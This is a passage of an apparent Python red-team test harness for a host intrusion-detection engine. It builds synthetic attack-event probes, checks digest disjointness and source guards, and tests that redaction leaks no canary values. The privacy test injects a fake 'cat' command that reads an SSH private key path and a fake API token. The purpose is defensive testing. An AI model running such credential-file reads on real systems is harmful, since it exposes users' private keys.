                cause_key=781001 + i,
            )
        )
    # Immediately after normal storm drains normal budget to the 2.0 emergency reserve floor,
    # fire an urgent crisis Immune event -> MUST still admit cue.wall_egress_hold!
    l5e_08_steps.append(
        _ev(
            t0 + 60 * SEC + 100 * MS,
            "immune",
            "impact",
            6.0,
            pid=78901,
            start_ns=78901,
            lineage_id=789001,
            cause_key=789001,
            tag="batt_reserve_floor_crisis_hold",
        )
    )
    # Snapshot wake count at start of steady-state window 1 (t0 + 61s)
    l5e_08_steps.append(_op("set_power", power="battery", tag="ss_win1_start"))
    # Phase 2 (61..121s): Steady-state combined NORMAL + CRITICAL storm on Battery (120 events @ 500ms)
    for i in range(120):
        ts = t0 + 61 * SEC + i * 500 * MS
        if i % 3 == 0:
            l5e_08_steps.append(
                _ev(ts, "immune", "impact", 6.0, pid=78200 + i, start_ns=78200 + i, lineage_id=782000 + i, cause_key=782000 + i)
            )
        else:
            l5e_08_steps.append(
                _ev(ts, "static", "execution", 3.8, pid=78200 + i, start_ns=78200 + i, lineage_id=782000 + i, cause_key=782000 + i)
            )
    l5e_08_steps.append(_op("set_power", power="battery", tag="ss_win1_end"))
    # Phase 3 (121..181s): Second steady-state 60s window on Battery (120 events @ 500ms)
    for i in range(120):
        ts = t0 + 121 * SEC + i * 500 * MS
        if i % 4 == 0:
            l5e_08_steps.append(
                _ev(ts, "immune", "impact", 6.2, pid=78400 + i, start_ns=78400 + i, lineage_id=784000 + i, cause_key=784000 + i)
            )
        else:
            l5e_08_steps.append(
                _ev(ts, "static", "execution", 3.8, pid=78400 + i, start_ns=78400 + i, lineage_id=784000 + i, cause_key=784000 + i)
            )
    l5e_08_steps.append(_op("set_power", power="battery", tag="ss_win2_end"))
    # Phase 4: Toggle to AC (220s -> refill full 32 tokens), fire 20 cues, toggle back to Battery, verify clamp + reserve floor
    l5e_08_steps.append(_op("set_power", power="ac", tag="toggle_ac"))
    for i in range(20):
        l5e_08_steps.append(
            _ev(t0 + 240 * SEC + i * 500 * MS, "static", "execution", 4.0, pid=78600 + i, start_ns=78600 + i, lineage_id=786000 + i, cause_key=786000 + i)
        )
    l5e_08_steps.append(_op("set_power", power="battery", tag="toggle_back_battery"))
    for i in range(30):
        l5e_08_steps.append(
            _ev(t0 + 251 * SEC + i * 500 * MS, "static", "execution", 3.8, pid=78700 + i, start_ns=78700 + i, lineage_id=787000 + i, cause_key=787000 + i)
        )
    l5e_08_steps.append(
        _ev(
            t0 + 266 * SEC + 100 * MS,
            "immune",
            "impact",
            6.0,
            pid=78902,
            start_ns=78902,
            lineage_id=789002,
            cause_key=789002,
            tag="post_toggle_reserve_crisis_hold",
        )
    )
    probes.append({
        "probe_id": "L5E_08_UNSEEN_BATTERY_AC_VOI_STORM_STEADY_21MIN_RESERVE_AND_L2_SRAM",
        "category": "unseen_voi_storm_and_l2_sram",
        "root_causes": ["RC-06", "RC-07", "RC-24"],
        "mode": "strict",
        "power": "battery",
        "steps": l5e_08_steps,
        "summary": "Unseen Battery/AC VoI storm & L2 SRAM ceiling: proves combined Battery steady-state wakes <= 21/min across two consecutive 60s windows, crisis reserve floor admits WallEgressHold under normal starvation pre- and post-AC toggle, and fixed_memory_bytes() <= 524,288 B.",
    })

    # ------------------------------------------------------------------
    # L5E_09: Unseen Shadow vs Off vs Adaptive vs Strict Mode Rollback
    #         & Zero-PII Privacy/Redaction Audit
    # ------------------------------------------------------------------
    l5e_09_steps: list[dict[str, Any]] = [
        # 1. Start in Adaptive: publish clipboard bridge (peer_hash=790011) + corroborated R3 attack
        _ev(t0, "intent", "initial_access", 4.4, pid=0, start_ns=0, lineage_id=0, peer_hash=790011, cause_key=791001, edge_kind="clipboard"),
        _ev(t0 + 100 * MS, "memory", "defense_evasion", 5.2, pid=7901, start_ns=79001, lineage_id=790001, cause_key=791002),
        _ev(t0 + 200 * MS, "network", "exfil_c2", 5.4, pid=7901, start_ns=79001, lineage_id=790001, cause_key=791003, tag="m_adaptive_r3"),
        # 2. Switch to Shadow: clears clipboard_bridge + caps severe 4-plane + R5 Integrity attack at <= R2!
        _op("set_mode", mode="shadow", tag="sw_shadow"),
        _ev(t0 + 1 * SEC, "memory", "defense_evasion", 5.2, pid=7902, start_ns=79002, lineage_id=790002, cause_key=792001),
        _ev(t0 + 1 * SEC + 50 * MS, "network", "exfil_c2", 5.4, pid=7902, start_ns=79002, lineage_id=790002, cause_key=792002),
        _ev(t0 + 1 * SEC + 100 * MS, "deception", "credential", 8.5, pid=7902, start_ns=79002, lineage_id=790002, cause_key=792003, verified_trap=True, hard_invariant=True, tag="m_shadow_capped_r2"),
        _ev(t0 + 1 * SEC + 150 * MS, "integrity", "priv_esc", 15.0, pid=7902, start_ns=79002, lineage_id=790002, cause_key=792004, hard_invariant=True, tag="m_shadow_integrity_capped_r2"),
        # Clear integrity freeze before testing Off/Strict/Adaptive transitions
        _op("force_resume_after_integrity_reset"),
        # 3. Switch to Off: zero cues, zero mutations, R0 skipped_fastpath!
        _op("set_mode", mode="off", tag="sw_off"),
        _ev(t0 + 2 * SEC, "memory", "defense_evasion", 9.0, pid=7903, start_ns=79003, lineage_id=790003, cause_key=793001),
        _ev(t0 + 2 * SEC + 50 * MS, "network", "exfil_c2", 9.0, pid=7903, start_ns=79003, lineage_id=790003, cause_key=793002, tag="m_off_noop_r0"),
        # 4. Switch to Strict: verify cleared clipboard bridge (790011) does NOT transfer + borderline 2-plane (~3.35) hits R3!
        _op("set_mode", mode="strict", tag="sw_strict"),
        _ev(t0 + 3 * SEC, "kernel", "execution", 3.6, pid=7904, start_ns=79004, lineage_id=790004, peer_hash=790011, cause_key=794001, edge_kind="clipboard_exec", tag="m_strict_clip_cleared_no_intent"),
        _ev(t0 + 4 * SEC, "memory", "defense_evasion", 4.1, pid=7905, start_ns=79005, lineage_id=790005, cause_key=795001),
        _ev(t0 + 4 * SEC + 50 * MS, "network", "exfil_c2", 4.1, pid=7905, start_ns=79005, lineage_id=790005, cause_key=795002, tag="m_strict_borderline_r3"),
        # 5. Switch back to Adaptive: identical borderline 2-plane (~3.34 < 3.65) stays R2, while full chain reaches R4!
        _op("set_mode", mode="adaptive", tag="sw_adaptive"),
        _ev(t0 + 5 * SEC, "memory", "defense_evasion", 4.1, pid=7906, start_ns=79006, lineage_id=790006, cause_key=796001),
        _ev(t0 + 5 * SEC + 50 * MS, "network", "exfil_c2", 4.1, pid=7906, start_ns=79006, lineage_id=790006, cause_key=796002, tag="m_adaptive_borderline_r2"),
        _ev(t0 + 5 * SEC + 100 * MS, "static", "execution", 5.4, pid=7906, start_ns=79006, lineage_id=790006, cause_key=796003),
        _ev(t0 + 5 * SEC + 150 * MS, "kernel", "persistence", 4.8, pid=7906, start_ns=79006, lineage_id=790006, cause_key=796004, tag="m_adaptive_full_r4"),
    ]
    probes.append({
        "probe_id": "L5E_09_UNSEEN_MODE_ROLLBACK_SHADOW_OFF_ADAPTIVE_STRICT_AND_PRIVACY",
        "category": "unseen_mode_rollback_and_privacy",
        "root_causes": ["RC-10", "RC-11"],
        "mode": "adaptive",
        "power": "battery",
        "steps": l5e_09_steps,
        "extra_spec": {"check_privacy_redaction_and_catalog": True},
        "summary": "Unseen Shadow vs Off vs Adaptive vs Strict mode rollback & privacy audit: verifies 0 enforcement actions in Shadow/Off, clipboard_bridge & corroborated_pids clearing, Strict vs Adaptive threshold separation, and 0 PII/canary leaks in redact_mesh_summary & status_snapshot.",
    })

    # ------------------------------------------------------------------
    # L5E_10: Unseen Adversarial Fuzz & Parity Stress (exec_roles churn +
    #         CauseSlot cross-plane moves + NaN/+-Inf/u64::MAX/ts=0)
    # ------------------------------------------------------------------
    l5e_10_steps: list[dict[str, Any]] = []
    # Part 1: High-churn exec_roles rotation across 80 PIDs (Esys + non-Esys + non-canonical + unregister + PID 0/1)
    role_paths = [
        "/usr/bin/gnome-shell",
        "/usr/bin/pipewire",
        "/usr/bin/apt",
        "/usr/bin/cargo",
        "/usr/bin/firefox",
        "/usr/bin/borg",
        "/usr/bin/podman",
        "/usr/bin/code",
        "/usr/bin/keepassxc",
        "/usr/bin/steam",
        "/usr/bin/../tmp/gnome-shell",
        "/usr/bin//dbus-daemon",
        "/usr/bin/./pipewire",
        "/usr/bin/Xorg/",
        "",
    ]
    for i in range(80):
        p = 80000 + i
        s = 800000 + i
        l5e_10_steps.append(_op("register_exec_role", pid=p, start_ns=s, verified_path=role_paths[i % len(role_paths)]))
        if i % 3 == 0:
            l5e_10_steps.append(_op("register_exec_role", pid=p, start_ns=s, verified_path=role_paths[(i + 5) % len(role_paths)]))
        if i % 5 == 0:
            l5e_10_steps.append(_op("unregister_exec_role", pid=p, start_ns=s))
    l5e_10_steps.append(_op("register_exec_role", pid=0, start_ns=0, verified_path="/usr/bin/gnome-shell"))
    l5e_10_steps.append(_op("unregister_exec_role", pid=0, start_ns=0))
    l5e_10_steps.append(_op("register_exec_role", pid=1, start_ns=1, verified_path=""))
    l5e_10_steps.append(_op("unregister_exec_role", pid=1, start_ns=1))

    # Part 2: CauseSlot 16-slot saturation + rejected & accepted cross-plane moves + blocked Kernel downgrade
    # Fill 6 Network slots (e=50.0) on lineage 800001
    for j in range(6):
        l5e_10_steps.append(
            _ev(t0 + j * 5 * MS, "network", "exfil_c2", 50.0, pid=80901, start_ns=809001, lineage_id=800001, cause_key=801000 + j)
        )
    # Fill 6 Static slots (e=48.0)
    for j in range(6):
        l5e_10_steps.append(
            _ev(t0 + (40 + j * 5) * MS, "static", "execution", 48.0, pid=80901, start_ns=809001, lineage_id=800001, cause_key=801100 + j)
        )
    # Fill 4 Memory slots (e=45.0) -> all 16 CauseSlots occupied!
    for j in range(4):
        l5e_10_steps.append(
            _ev(t0 + (80 + j * 5) * MS, "memory", "defense_evasion", 45.0, pid=80901, start_ns=809001, lineage_id=800001, cause_key=801200 + j)
        )
    # Attempt rejected cross-plane move (Memory cause 801200 -> Network at 49.0 <= 50.0 -> pure no-op!)
    l5e_10_steps.append(
        _ev(t0 + 120 * MS, "network", "exfil_c2", 49.0, pid=80901, start_ns=809001, lineage_id=800001, cause_key=801200, tag="fuzz_rejected_cross_plane_noop")
    )
    # Attempt blocked specialized-plane -> Kernel downgrade (Memory cause 801201 -> Kernel at 50.0 -> stays Memory!)
    l5e_10_steps.append(
        _ev(t0 + 130 * MS, "kernel", "persistence", 50.0, pid=80901, start_ns=809001, lineage_id=800001, cause_key=801201, tag="fuzz_kernel_downgrade_blocked")
    )
    # Attempt accepted cross-plane move (Memory cause 801202 -> Deception at 49.5 -> moves cleanly!)
    l5e_10_steps.append(
        _ev(t0 + 140 * MS, "deception", "credential", 49.5, pid=80901, start_ns=809001, lineage_id=800001, cause_key=801202, verified_trap=True, tag="fuzz_accepted_cross_plane_move")
    )

    # Part 3: Extreme numeric / timestamp / NaN / +-Inf / u64::MAX / ts=0 / echo / forged nonce fuzz
    l5e_10_steps.extend([
        _ev(0, "kernel", "execution", 1.0, e_value_special="nan", pid=80902, start_ns=809002, lineage_id=800002, cause_key=0, tag="fuzz_ts0_nan"),
        _ev(0, "static", "execution", 1.0, e_value_special="inf", pid=80902, start_ns=809002, lineage_id=800002, cause_key=MAX_U64, tag="fuzz_ts0_inf"),
        _ev(t0 + 200 * MS, "static", "execution", 1.0, e_value_special="-inf", pid=80902, start_ns=809002, lineage_id=800002, cause_key=MAX_U64),
        _ev(t0 + 210 * MS, "memory", "defense_evasion", -1e9, pid=80902, start_ns=809002, lineage_id=800002, cause_key=802001),
        _ev(t0 + 220 * MS, "memory", "defense_evasion", 1e308, pid=80902, start_ns=809002, lineage_id=800002, cause_key=802002, cue_nonce=123456789, tag="fuzz_huge_e_forged_nonce"),
        _ev(t0 + 230 * MS, "network", "exfil_c2", 9.0, pid=80902, start_ns=809002, lineage_id=800002, cause_key=802003, independent_physical=False, tag="fuzz_echo_rejected"),
        _ev(t0 - 30 * SEC, "network", "exfil_c2", 5.8, pid=80902, start_ns=809002, lineage_id=800002, cause_key=802004, tag="fuzz_backward_ts"),
        _ev(MAX_U64, "kernel", "persistence", 5.0, pid=80902, start_ns=809002, lineage_id=800002, cause_key=802005, tag="fuzz_u64_max_persist"),
        _ev(MAX_U64, "deception", "credential", 8.5, pid=80902, start_ns=809002, lineage_id=800002, cause_key=802006, verified_trap=True, hard_invariant=True, tag="fuzz_u64_max_canary"),
        # PID 1 still protected at u64::MAX after empty register_exec_role + unregister_exec_role
        _ev(MAX_U64, "memory", "defense_evasion", 5.2, pid=1, start_ns=1, lineage_id=1, cause_key=803001),
        _ev(MAX_U64, "network", "exfil_c2", 5.4, pid=1, start_ns=1, lineage_id=1, cause_key=803002, tag="fuzz_pid1_esys_r2"),
    ])
    probes.append({
        "probe_id": "L5E_10_UNSEEN_ADVERSARIAL_FUZZ_EXEC_CHURN_CAUSE_MOVES_EXTREME_PARITY",
        "category": "unseen_adversarial_fuzz_parity",
        "root_causes": ["RC-13", "RC-28", "RC-30", "RC-31", "RC-34"],
        "mode": "strict",
        "power": "battery",
        "steps": l5e_10_steps,
        "summary": "Unseen adversarial fuzz & parity stress: 80-PID exec_roles churn + 16-slot CauseSlot cross-plane moves + NaN/+-Inf/-1e9/1e308/ts=0/u64::MAX/echo/forged-nonce verifying 100% Rust<->Python EQ parity and finite log_e.",
    })

    return probes


def verify_sha256_disjointness(probes: list[dict[str, Any]]) -> dict[str, Any]:
    """Assert ZERO SHA-256 overlap against ALL 116 prior unique digests."""
    prior_corpus: set[str] = set()
    manifest = mesh_corpus.corpus_manifest()
    for dig in manifest["digests"].values():
        prior_corpus.add(str(dig))
    assert PRIOR_S7_REPORT.exists(), f"Missing {PRIOR_S7_REPORT}"
    s7 = json.loads(PRIOR_S7_REPORT.read_text(encoding="utf-8"))
    for dig in s7.get("corpus_manifest", {}).get("digests", {}).values():
        prior_corpus.add(str(dig))

    def _load_probe_digests(path: Path) -> set[str]:
        assert path.exists(), f"Missing {path}"
        out: set[str] = set()
        for row in json.loads(path.read_text(encoding="utf-8")).get("probes", []):
            if isinstance(row, dict) and row.get("sha256_digest"):
                out.add(str(row["sha256_digest"]))
        return out

    prior_rt4 = _load_probe_digests(PRIOR_RT4_RESULTS)
    prior_rt5 = _load_probe_digests(PRIOR_RT5_RESULTS)
    prior_rt5b = _load_probe_digests(PRIOR_RT5B_RESULTS)
    prior_rt5c = _load_probe_digests(PRIOR_RT5C_RESULTS)
    prior_rt5d = _load_probe_digests(PRIOR_RT5D_RESULTS)

    all_prior = prior_corpus | prior_rt4 | prior_rt5 | prior_rt5b | prior_rt5c | prior_rt5d
    assert len(prior_corpus) == 26, f"Expected 26 corpus digests, got {len(prior_corpus)}"
    assert len(prior_rt4) == 28, f"Expected 28 Law 4 digests, got {len(prior_rt4)}"
    assert len(prior_rt5) == 18, f"Expected 18 Law 5 digests, got {len(prior_rt5)}"
    assert len(prior_rt5b) == 16, f"Expected 16 Law 5b digests, got {len(prior_rt5b)}"
    assert len(prior_rt5c) == 16, f"Expected 16 Law 5c digests, got {len(prior_rt5c)}"
    assert len(prior_rt5d) == 12, f"Expected 12 Law 5d digests, got {len(prior_rt5d)}"
    assert len(all_prior) == 116, f"Expected 116 combined unique prior digests, got {len(all_prior)}"

    probe_digests: dict[str, str] = {}
    overlaps: list[dict[str, str]] = []
    seen: set[str] = set()
    for pr in probes:
        d1 = _canonical_probe_digest(pr)
        d2 = _corpus_style_digest(pr)
        assert d1 not in seen, f"Duplicate Law 5e probe digest: {pr['probe_id']}"
        seen.add(d1)
        probe_digests[pr["probe_id"]] = d1
        if d1 in all_prior:
            overlaps.append({"probe_id": pr["probe_id"], "digest": d1, "kind": "canonical"})
        if d2 in all_prior:
            overlaps.append({"probe_id": pr["probe_id"], "digest": d2, "kind": "corpus_schema"})

    assert len(overlaps) == 0, f"SHA-256 overlap detected: {overlaps}"
    return {
        "prior_corpus_count": len(prior_corpus),
        "prior_law4_count": len(prior_rt4),
        "prior_law5_count": len(prior_rt5),
        "prior_law5b_count": len(prior_rt5b),
        "prior_law5c_count": len(prior_rt5c),
        "prior_law5d_count": len(prior_rt5d),
        "prior_digest_count": len(all_prior),
        "probe_count": len(probes),
        "unique_probe_digests": len(seen),
        "cumulative_redteam_probes": 28 + 18 + 16 + 16 + 12 + len(probes),
        "overlap_count": len(overlaps),
        "overlaps": overlaps,
        "probe_digests": probe_digests,
    }


def _inspect_live_h13_sources() -> dict[str, Any]:
    """Verify LIVE committed H13 (7ff2b2f) source guards for RC-34, RC-35, RC-36."""
    svc_text = SERVICE_RS_PATH.read_text(encoding="utf-8")
    svc_lines = svc_text.splitlines()
    mod_text = MOD_RS_PATH.read_text(encoding="utf-8")
    py_text = HEARTH_MESH_PY_PATH.read_text(encoding="utf-8")

    has_primary_line = 0
    uses_is_scoring_primary_card = False
    skips_redundant_major = False
    for idx, line in enumerate(svc_lines, start=1):
        if "let has_primary_card" in line:
            has_primary_line = idx
            snippet = "\n".join(svc_lines[idx - 1 : min(len(svc_lines), idx + 12)])
            uses_is_scoring_primary_card = (
                "MeshEngine::is_scoring_primary_card(c.rule)" in snippet
            )
            skips_redundant_major = 'if !(has_primary_card && c.rule == "fusion.major")' in snippet
            break

    rust_rc34_reg_guard = (
        "if ent.last_pid == pid && ent.last_start_ns == start_ns" in mod_text
        and "pub fn unregister_exec_role" in mod_text
    )
    py_rc34_reg_guard = (
        "if ent.last_pid == pid and ent.last_start_ns == start_ns:" in py_text
        and "def unregister_exec_role" in py_text
    )
    rust_rc35_bare_ttl = (
        "e.last_pid != obs.pid" in mod_text
        and "e.last_start_ns != 0" in mod_text
        and "raw_ts.saturating_sub(e.last_seen_ns) > UNVERIFIED_PID_TTL_NS" in mod_text
    )
    py_rc35_bare_ttl = (
        "ent_ref.last_pid != obs.pid" in py_text
        and "ent_ref.last_start_ns != 0" in py_text
        and "max(0, raw_ts - ent_ref.last_seen_ns) > UNVERIFIED_PID_TTL_NS" in py_text
    )

    return {
        "service_rs_has_primary_card_line": has_primary_line,
        "service_rs_uses_is_scoring_primary_card": uses_is_scoring_primary_card,
        "service_rs_skips_redundant_major": skips_redundant_major,
        "rust_rc34_last_pid_start_guard": rust_rc34_reg_guard,
        "py_rc34_last_pid_start_guard": py_rc34_reg_guard,
        "rust_rc35_bare_pid_ttl_and_owner_guard": rust_rc35_bare_ttl,
        "py_rc35_bare_pid_ttl_and_owner_guard": py_rc35_bare_ttl,
    }


def _check_privacy_redaction_and_catalog() -> dict[str, Any]:
    """Verify 0 PII/canary leaks in redact_mesh_summary, status_snapshot, ingest_raw, and core_alerts."""
    canaries = [
        "CANARY_SECRET_USER_ALICE",
        "/home/alice/.ssh/id_ed25519",
        "198.51.100.99",
        "sk_live_canary_token_999",
        "alice@corp.invalid",
    ]
    tampered_verdict = hmr.MeshVerdict(
        response_level=99,
        log_e_total=float("nan"),
        active_planes=("memory", canaries[1], canaries[0]),
        tactic_count=99,
        rule_id=canaries[0],
        cues=(
            hmr.CueCommand(cue_kind="cue.mem_inspect", target_pid=7999),
            hmr.CueCommand(cue_kind=canaries[3], target_pid=7999),
        ),
        learning_frozen=False,
    )
    tampered_stats = {
        "total_events": 42,
        "fastpath_skipped": 7,
        "cold_entities": 2,
        "latch_entities": 1,
        "cues_emitted": 3,
        "coalesced_wake_bursts": 2,
        "cues_clamped": 0,
        "learning_frozen": False,
        "raw_path": canaries[1],
        "src_ip": canaries[2],
        "email": canaries[4],
    }
    redacted = hmr.redact_mesh_summary(tampered_verdict, tampered_stats)
    redacted_json = json.dumps(redacted, sort_keys=True)
    redacted_leaks = [c for c in canaries if c in redacted_json]

    # Also test ingest_raw with attacker-injected PII fields + status_snapshot + Shadow corroborated_pids check
    eng_priv = hearth_mesh.HearthMeshEngine(mode="adaptive", power="battery")
    eng_priv.ingest_raw({
        "ts_ns": 180_000 * SEC,
        "plane": "memory",
        "tactic": "defense_evasion",
        "e_value": 5.2,
        "pid": 7988,
        "start_ns": 79888,
        "lineage_id": 798888,
        "cause_key": 7988881,
        "raw_cmdline": f"cat {canaries[1]} {canaries[3]}",
        "username": canaries[0],
        "remote_ip": canaries[2],
    })
    v_r3 = eng_priv.ingest_raw({
        "ts_ns": 180_000 * SEC + 50 * MS,
        "plane": "network",
        "tactic": "exfil_c2",
        "e_value": 5.4,
        "pid": 7988,
        "start_ns": 79888,
        "lineage_id": 798888,
        "cause_key": 7988882,
        "secret_email": canaries[4],
    })
    corr_in_adaptive = eng_priv.is_pid_corroborated(7988, 79888, now_ns=180_000 * SEC + 100 * MS)
    eng_priv.set_mode("shadow")
    corr_after_shadow = eng_priv.is_pid_corroborated(7988, 79888, now_ns=180_000 * SEC + 100 * MS)
    eng_priv.set_mode("off")
    corr_after_off = eng_priv.is_pid_corroborated(7988, 79888, now_ns=180_000 * SEC + 100 * MS)

    snap = hearth_mesh.status_snapshot(eng_priv)
    snap_json = json.dumps(snap, sort_keys=True)
    snap_leaks = [c for c in canaries if c in snap_json]

    redacted_live = hmr.redact_mesh_summary(v_r3, eng_priv.stats())
    redacted_live_json = json.dumps(redacted_live, sort_keys=True)
    live_leaks = [c for c in canaries if c in redacted_live_json]

    all_mesh_rules_in_core_alerts = all(
        rid in core_alerts.UNIFIED for rid in hmr.MESH_RULE_CATALOG
    )
    return {
        "redacted_rule_id_clamped": redacted["rule_id"] == "mesh.none",
        "redacted_level_clamped": redacted["response_level"] == 5,
        "redacted_log_e_finite": redacted["log_e_total"] == 0.0,
        "redacted_planes_filtered": list(redacted["active_planes"]) == ["memory"],
        "redacted_cues_filtered": list(redacted["cues"]) == ["cue.mem_inspect"],
        "redacted_leaks": redacted_leaks,
        "snapshot_leaks": snap_leaks,
        "live_redacted_leaks": live_leaks,
        "corr_in_adaptive": corr_in_adaptive,
        "corr_cleared_in_shadow": not corr_after_shadow,
        "corr_cleared_in_off": not corr_after_off,
        "all_mesh_rules_in_core_alerts": all_mesh_rules_in_core_alerts,
    }


def _resolve_e_val(st: dict[str, Any]) -> float:
    sp = st.get("e_value_special", "")
    if sp == "nan":
        return float("nan")
    if sp == "inf":
        return float("inf")
    if sp == "-inf":
        return float("-inf")
    return float(st["e_value"])


def _run_python_extra(probe: dict[str, Any], _eng: hearth_mesh.HearthMeshEngine) -> dict[str, Any]:
    spec = probe.get("extra_spec", {})
    extra: dict[str, Any] = {}
    if spec.get("check_h13_rc34_live_pipeline") or spec.get("check_h13_rc36_live_pipeline_and_service"):
        extra.update(_inspect_live_h13_sources())
    if spec.get("check_privacy_redaction_and_catalog"):
        extra.update(_check_privacy_redaction_and_catalog())
    return extra


def _run_python_steps(probe: dict[str, Any]) -> dict[str, Any]:
    eng = hearth_mesh.HearthMeshEngine(mode=probe["mode"], power=probe["power"])
    max_level = 0
    final_v = hmr.MeshVerdict()
    tagged: dict[str, dict[str, Any]] = {}
    emitted_cue_kinds: dict[str, int] = {}

    for st in probe["steps"]:
        act = st["action"]
        if act == "register_exec_role":
            eng.register_exec_role(int(st["pid"]), int(st["start_ns"]), str(st["verified_path"]))
            continue
        if act == "unregister_exec_role":
            eng.unregister_exec_role(int(st["pid"]), int(st["start_ns"]))
            continue
        if act == "set_mode":
            eng.set_mode(str(st["mode"]))
            if st.get("tag"):
                s = eng.stats()
                tagged[st["tag"]] = {
                    "response_level": 0,
                    "log_e_total": 0.0,
                    "active_planes": [],
                    "tactic_count": 0,
                    "rule_id": f"op.set_mode.{st['mode']}",
                    "cues": [],
                    "learning_frozen": eng.learning_frozen,
                    "skipped_fastpath": False,
                    "wakes_so_far": s["coalesced_wake_bursts"],
                }
            continue
        if act == "set_power":
            eng.set_power(str(st["power"]))
            if st.get("tag"):
                s = eng.stats()
                tagged[st["tag"]] = {
                    "response_level": 0,
                    "log_e_total": 0.0,
                    "active_planes": [],
                    "tactic_count": 0,
                    "rule_id": f"op.set_power.{st['power']}",
                    "cues": [],
                    "learning_frozen": eng.learning_frozen,
                    "skipped_fastpath": False,
                    "wakes_so_far": s["coalesced_wake_bursts"],
                }
            continue
        if act == "resume_learning":
            eng.resume_learning()
            continue
        if act == "force_resume_after_integrity_reset":
            eng.force_resume_after_integrity_reset()
            continue
        if act == "ingest":
            obs = hmr.MeshObservation(
                ts_ns=int(st["ts_ns"]),
                plane=st["plane"],
                tactic=st["tactic"],
                e_value=_resolve_e_val(st),
                pid=int(st["pid"]),
                start_ns=int(st["start_ns"]),
                lineage_id=int(st["lineage_id"]),
                artifact_ino=int(st["artifact_ino"]),
                peer_hash=int(st["peer_hash"]),
                cause_key=int(st["cause_key"]),
                edge_kind=st["edge_kind"],
                target_lineage=int(st["target_lineage"]),
                benign_role=st["benign_role"],
                hard_invariant=bool(st["hard_invariant"]),
                verified_trap=bool(st["verified_trap"]),
                cue_nonce=int(st["cue_nonce"]),
                independent_physical=bool(st["independent_physical"]),
                telemetry_loss=bool(st["telemetry_loss"]),
            )
            v = eng.ingest(obs)
        else:
            continue

        final_v = v
        if v.response_level > max_level:
            max_level = v.response_level
        step_cues: list[str] = []
        for c in v.cues:
            emitted_cue_kinds[c.cue_kind] = emitted_cue_kinds.get(c.cue_kind, 0) + 1
            step_cues.append(c.cue_kind)
        if st.get("tag"):
            tagged[st["tag"]] = {
                "response_level": v.response_level,
                "log_e_total": round(float(v.log_e_total), 4),
                "active_planes": list(v.active_planes),
                "tactic_count": v.tactic_count,
                "rule_id": v.rule_id,
                "cues": step_cues,
                "learning_frozen": v.learning_frozen,
                "skipped_fastpath": v.skipped_fastpath,
            }

    extra = _run_python_extra(probe, eng)
    st_dict = eng.stats()
    return {
        "max_level": max_level,
        "final_level": final_v.response_level,
        "final_rule_id": final_v.rule_id,
        "final_log_e": round(float(final_v.log_e_total), 4),
        "final_active_planes": list(final_v.active_planes),
        "final_tactic_count": final_v.tactic_count,
        "cues_emitted": st_dict["cues_emitted"],
        "coalesced_wake_bursts": st_dict["coalesced_wake_bursts"],
        "cues_clamped": st_dict["cues_clamped"],
        "learning_frozen": st_dict["learning_frozen"],
        "cold_entities": st_dict["cold_entities"],
        "latch_entities": st_dict["latch_entities"],
        "emitted_cue_counts": dict(sorted(emitted_cue_kinds.items())),
        "tagged": tagged,
        "extra": extra,
    }


RUST_DRIVER_MAIN_RS = textwrap.dedent(r"""
use hearth_abi::{Class, Event, Kind, Reason, MEMFD, SECOND, V2_SIZE};
use hearth_fusion::mesh::{
    BenignRole, EdgeKind, MeshEngine, MeshMode, MeshObservation, MeshPower, Plane, Tactic,
};
use hearth_fusion::{Card, Context, Pipeline};
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::io::{self, Read};

#[derive(Deserialize)]
struct StepIn {
    action: String,
    #[serde(default)]
    tag: String,
    #[serde(default)]
    ts_ns: u64,
    #[serde(default)]
    plane: String,
    #[serde(default)]
    tactic: String,
    #[serde(default)]
    e_value: f64,
    #[serde(default)]
    e_value_special: String,
    #[serde(default)]
    pid: u32,
    #[serde(default)]
    start_ns: u64,
    #[serde(default)]
    lineage_id: u64,
    #[serde(default)]
    artifact_ino: u64,
    #[serde(default)]
    peer_hash: u64,
    #[serde(default)]
    cause_key: u64,
    #[serde(default)]
    edge_kind: String,
    #[serde(default)]
    target_lineage: u64,
    #[serde(default)]
    benign_role: String,
    #[serde(default)]
    hard_invariant: bool,
    #[serde(default)]
    verified_trap: bool,
    #[serde(default)]
    cue_nonce: u64,
    #[serde(default = "default_true")]
    independent_physical: bool,
    #[serde(default)]
    telemetry_loss: bool,
    #[serde(default)]
    verified_path: String,
    #[serde(default)]
    power: String,
    #[serde(default)]
    mode: String,
}

fn default_true() -> bool {
    true
}

#[derive(Deserialize)]
struct ProbeIn {
    probe_id: String,
    mode: String,
    power: String,
    steps: Vec<StepIn>,
    #[serde(default)]
    extra_spec: BTreeMap<String, serde_json::Value>,
}

#[derive(Serialize)]
struct TaggedOut {
    response_level: u8,
    log_e_total: f64,
    active_planes: Vec<String>,
    tactic_count: u8,
    rule_id: String,
    cues: Vec<String>,
    learning_frozen: bool,
    skipped_fastpath: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    wakes_so_far: Option<u64>,
}

#[derive(Serialize)]
struct ProbeOut {
    probe_id: String,
    max_level: u8,
    final_level: u8,
    final_rule_id: String,
    final_log_e: f64,
    final_active_planes: Vec<String>,
    final_tactic_count: u8,
    cues_emitted: u64,
    coalesced_wake_bursts: u64,
    cues_clamped: u64,
    learning_frozen: bool,
    cold_entities: usize,
    latch_entities: usize,
    fixed_memory_bytes: usize,
    emitted_cue_counts: BTreeMap<String, u64>,
    tagged: BTreeMap<String, TaggedOut>,
    extra: BTreeMap<String, serde_json::Value>,
}

fn parse_mode(s: &str) -> MeshMode {
    match s {
        "off" => MeshMode::Off,
        "shadow" => MeshMode::Shadow,
        "strict" => MeshMode::Strict,
        _ => MeshMode::Adaptive,
    }
}

fn parse_power(s: &str) -> MeshPower {
    match s {
        "ac" => MeshPower::AcPower,
        _ => MeshPower::Battery,
    }
}

fn parse_plane(s: &str) -> Plane {
    match s {
        "static" => Plane::Static,
        "kernel" => Plane::Kernel,
        "memory" => Plane::Memory,
        "network" => Plane::Network,
        "deception" => Plane::Deception,
        "intent" => Plane::Intent,
        "immune" => Plane::Immune,
        "integrity" => Plane::Integrity,
        _ => Plane::Kernel,
    }
}

fn parse_tactic(s: &str) -> Tactic {
    match s {
        "recon" => Tactic::Recon,
        "initial_access" => Tactic::InitialAccess,
        "execution" => Tactic::Execution,
        "persistence" => Tactic::Persistence,
        "priv_esc" => Tactic::PrivEsc,
        "defense_evasion" => Tactic::DefenseEvasion,
        "credential" => Tactic::Credential,
        "lateral" => Tactic::Lateral,
        "exfil_c2" => Tactic::ExfilC2,
        "impact" => Tactic::Impact,
        _ => Tactic::Execution,
    }
}

